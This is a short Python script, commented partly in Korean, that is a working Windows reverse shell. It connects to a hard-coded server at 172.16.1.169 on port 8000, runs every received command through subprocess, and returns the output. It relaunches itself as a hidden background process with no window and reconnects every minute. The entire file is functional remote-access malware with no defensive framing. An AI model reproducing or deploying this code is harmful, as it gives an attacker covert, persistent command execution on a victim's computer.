import sys
import os
import subprocess
import time
import socket

ServerIP = "172.16.1.169"
ServerPort = 8000

def reverse_shell(host, port):
    # print("try to connect")
    try:
        client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        client.connect((host, port))
        # print(f"Connected to {host}:{port}")

        while True:
            # 서버로부터 명령 수신
            command = client.recv(1024).decode("utf-8")
            if command.lower() == "exit":
                break

            # 명령 실행
            output = subprocess.getoutput(command)
            if not output:
                output = "Command executed with no output."

            # 실행 결과를 서버로 전송
            client.send(output.encode("utf-8"))

        client.close()
    except Exception as e:
        pass
        # print(f"Error: {e}")
        # sys.exit(0) # 이거 삭제해야함

def run_in_background():
    if not hasattr(sys, 'frozen') and not os.getenv("RUN_IN_BACKGROUND"):
        # Relaunch the script in the background
        env = os.environ.copy()
        env["RUN_IN_BACKGROUND"] = "1"  # Set an environment variable to indicate background mode

        # Use STARTUPINFO to hide the window
        startupinfo = subprocess.STARTUPINFO()
        startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW

        subprocess.Popen(
            [sys.executable] + sys.argv,
            creationflags=subprocess.CREATE_NO_WINDOW,
            env=env,
            startupinfo=startupinfo  # Add this line
        )
        return  # 현재 프로세스를 종료하지 않고 반환

# Check if the script is already running in the background
if __name__ == "__main__":
    run_in_background()
    # Your main code logic here
    # Run the HTTP server in the background without showing a cmd window
    while True:
        # main code
        reverse_shell(ServerIP, ServerPort)
        time.sleep(60)